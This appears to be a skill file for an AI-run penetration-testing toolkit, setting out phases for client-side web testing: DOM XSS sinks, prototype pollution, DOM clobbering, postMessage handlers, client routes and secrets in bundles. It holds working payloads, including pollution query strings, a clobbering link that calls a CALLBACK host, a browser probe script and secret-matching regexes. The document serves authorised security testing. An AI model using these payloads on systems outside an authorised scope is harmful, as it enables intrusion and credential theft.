---
name: vuln-client-side
description: "Test the browser-side surface: DOM sinks reachable from URL input, prototype pollution through query and JSON merges, DOM clobbering, postMessage handlers with weak origin checks, and secrets left in client storage or bundles. Browser-driven where a browser is the only way to see the behaviour. Triggers: 'client side', 'dom xss', 'dom clobbering', 'prototype pollution', 'postmessage', 'web messaging', 'localstorage token', 'spa route', 'client-side path traversal', 'vuln-client-side'."
attack: [T1059.007]
cwe: [CWE-79, CWE-1321]
wstg: [WSTG-CLNT-01, WSTG-CLNT-11, WSTG-CLNT-12]
last_reviewed: 2026-12-15
risk: medium
intensity: [stealth, balanced, aggressive]
---

# Client-Side Vulnerabilities

Covers what the browser does with attacker-influenced input: DOM sinks, prototype pollution, globals
shadowed by injected markup, message handlers that trust any origin, and secrets shipped to the
client. Server-side XSS filtering does not protect any of this — no request has to leave the page.

## Preconditions

- Engagement initialized via `engagement-start`; target in `scope.txt`
- `kratos-tools` running through the healthy gateway — every command via `kx`
- `playwright` is in the image with Chromium; a browser is required for the message and sink phases
- `engagement-conventions` read — marker is `pwned-<engagement_id>`

## Phases

### Phase 1 — Collect the client code

Fetch the bundles the page loads, then search them instead of guessing at sinks.

```bash
docker exec kratos-tools bash -lc 'mkdir -p /workspace/logs/vuln-client-side/js; curl -s "https://TARGET/" | grep -oE "/[A-Za-z0-9._/-]+\.js" | sort -u | tee /workspace/logs/vuln-client-side/bundles.txt'
```

```bash
docker exec kratos-tools bash -lc 'cd /workspace/logs/vuln-client-side/js && while read -r u; do curl -s -O "https://TARGET$u"; done < ../bundles.txt; grep -lE "innerHTML|document\.write|eval\(|new Function|postMessage|addEventListener\(.message" *.js | tee /workspace/logs/vuln-client-side/sink-files.txt'
```

### Phase 2 — DOM sinks reachable from the URL

The source is usually `location.hash`, `location.search`, or `document.referrer`. Find the path from
one of those to a sink, then prove it with the marker — not with `alert()`.

```bash
docker exec kratos-tools bash -lc 'grep -nE "location\.(hash|search|href)|URLSearchParams" /workspace/logs/vuln-client-side/js/*.js | head -20 | tee /workspace/logs/vuln-client-side/sources.txt'
```

Test each candidate in the browser console by navigating with the payload in the fragment. The marker
must appear in the DOM, proving the sink executed:

```bash
docker exec kratos-tools bash -lc 'curl -s -o /dev/null -w "%{http_code}\n" "https://TARGET/#pwned-ENGID"'
```

Browser-confirmed proof belongs in the evidence package as a screenshot and the exact URL.

### Phase 3 — Prototype pollution

Two shapes matter: a query-string parser that merges into an object, and a JSON body merged without
an own-property check. Test with a harmless property first.

```bash
docker exec kratos-tools bash -lc 'for q in "__proto__[pwned]=ENGID" "constructor[prototype][pwned]=ENGID" "__proto__.pwned=ENGID"; do code=$(curl -s -o /dev/null -w "%{http_code}" "https://TARGET/?$q"); echo "$code ?$q"; done | tee /workspace/logs/vuln-client-side/proto-params.txt'
```

Client-side libraries are the usual culprit: confirm in the browser that `({}).pwned` is `ENGID`
after the page loads. A property visible on a plain object is the proof; escalation to a gadget is a
separate continuation.

### Phase 4 — DOM clobbering

Injected markup can shadow a global the script relies on, changing behaviour without any script
execution. Look for code that reads a global by name (`window.config`, `document.forms[0].action`).

```bash
docker exec kratos-tools bash -lc 'grep -nE "window\.[a-zA-Z_]+|document\.(forms|images|getElementById)" /workspace/logs/vuln-client-side/js/*.js | head -25 | tee /workspace/logs/vuln-client-side/clobber-candidates.txt'
```

Prove it by injecting `<a id="config" href="https://CALLBACK/pwned-ENGID">` where the page reflects
markup, then observing the script use the injected value — a request to your callback is the
strongest evidence.

### Phase 5 — postMessage handlers

A handler without an origin check accepts messages from any window. Drive it from the page itself
with Playwright, so the test stays inside the browser context and needs no external server.

Write this to the engagement directory (create `/workspace/scripts/` if it does not exist) and run
it — the browser is the only way to reach the handler without a second origin:

```python
from playwright.sync_api import sync_playwright

TARGET = "https://TARGET"
MARKER = "pwned-ENGID"

with sync_playwright() as p:
    browser = p.chromium.launch()
    page = browser.new_page()
    seen = []
    page.on("console", lambda m: seen.append(m.text))
    page.goto(TARGET, wait_until="networkidle")
    # post from an unrelated origin is not possible here; emulate the "no origin check" case
    page.evaluate("m => window.postMessage(m, '*')", {"type": "pwned", "marker": MARKER})
    page.wait_for_timeout(1500)
    print("console:", seen)
    print("marker in dom:", MARKER in page.content())
    browser.close()
```

```bash
docker exec kratos-tools bash -lc 'python3 /workspace/scripts/postmessage-probe.py | tee /workspace/logs/vuln-client-side/postmessage.txt'
```

A handler that acts on the message without checking `event.origin` is the finding. Record which
sink it reaches — storage write, navigation, HTML injection.

### Phase 6 — Client-side routing

Single-page apps authorise routes in the client, which controls rendering and nothing else. Navigate
directly to admin routes and record what renders.

```bash
docker exec kratos-tools bash -lc 'for r in /admin /settings/admin /internal/users /debug; do code=$(curl -s -o /dev/null -w "%{http_code}" "https://TARGET$r"); echo "$code $r"; done | tee /workspace/logs/vuln-client-side/routes.txt'
```

A rendered admin view with data behind it is an API authorization finding (`vuln-bfla`); a rendered
view with no data is a cosmetic issue. Distinguish them before reporting — this is where client-side
findings most often get overstated.

If a CAPTCHA, consent screen or login gate blocks the browser, do not automate around it: request
an expiring operator handoff with `python scripts/kratos-operator.py ask --reason captcha --target
https://TARGET/...` (`kratos operator ask`), pause while `kx` refuses (exit 10), and resume after
the operator runs `kratos operator complete <id>`. Never automate an OTP/MFA step.

### Phase 7 — Secrets in client storage and bundles

Tokens in `localStorage` are readable by any XSS, and keys in bundles are readable by anyone.

```bash
docker exec kratos-tools bash -lc 'grep -hoE "(AIza[0-9A-Za-z_-]{20,}|sk_live_[0-9A-Za-z]{10,}|eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,})" /workspace/logs/vuln-client-side/js/*.js | sort -u | tee /workspace/logs/vuln-client-side/secrets.txt'
```

Report the exposure; do not use the key. Testing a found key against its provider is out of scope
here — `report-generation` records it as a finding.

## Expected output

- The sink and the source, with the exact URL or message that reaches it
- Whether prototype pollution is visible on a plain object after load
- Whether a message handler acts without an origin check, and on what
- Which admin routes render, and whether data comes back with them
- Secrets found in bundles or storage, listed but not used

## Evidence

Save under `.pentest/engagement/<target>/evidence/vuln-client-side-<sink>/`:

- The page source, bundle excerpts, and the exact payload URL
- `pm-probe` output, screenshots for browser-confirmed proof
- `proto-params.txt`, `routes.txt`, `secrets.txt`
- `README.md` — source → sink path and why the server cannot prevent it

Append findings with class `vuln-client-side`. State whether the proof required a browser.

## PoC

**The marker must be produced by the client, not by the server.**

- DOM sink: marker in the rendered DOM after navigation to the payload URL
- Prototype pollution: `({}).pwned === "ENGID"` in the page context
- Clobbering: the script used the injected element — a callback request proves it
- postMessage: handler acted without an origin check

A reflected marker in the HTML is XSS (`vuln-xss`), not a client-side finding.

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| Stored or reflected XSS with server-side reach | `vuln-xss` | in scope; marker payload only |
| Admin view rendering with data | `vuln-bfla` | in scope; API-level proof required |
| Token theft through a client sink | `vuln-auth-session` | in scope; own test account only |
| Prototype pollution reaching a server-side merge | `vuln-mass-assignment` | in scope; own-account objects |

## Next phase

- → `vuln-xss` when the sink also reflects server-side
- → `vuln-bfla` when a client route reveals a server authorization gap
- → `report-generation` when the sink inventory is complete

## Definition of done

- [ ] Sources/sinks, DOM/prototype/postMessage/route/storage checks evidenced with browser/payload marker; CAPTCHA handoff recorded if hit.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- Browser automation does not cover every framework/CSP; a client view without data is cosmetic; server authz routes to vuln-bfla/vuln-idor.

## References

- OWASP WSTG — DOM XSS: https://owasp.org/www-project-web-security-testing-guide/
- OWASP WSTG — Web messaging: https://owasp.org/www-project-web-security-testing-guide/
- OWASP WSTG — Browser storage: https://owasp.org/www-project-web-security-testing-guide/
- Playwright — Python API: https://playwright.dev/python/docs/api/class-playwright
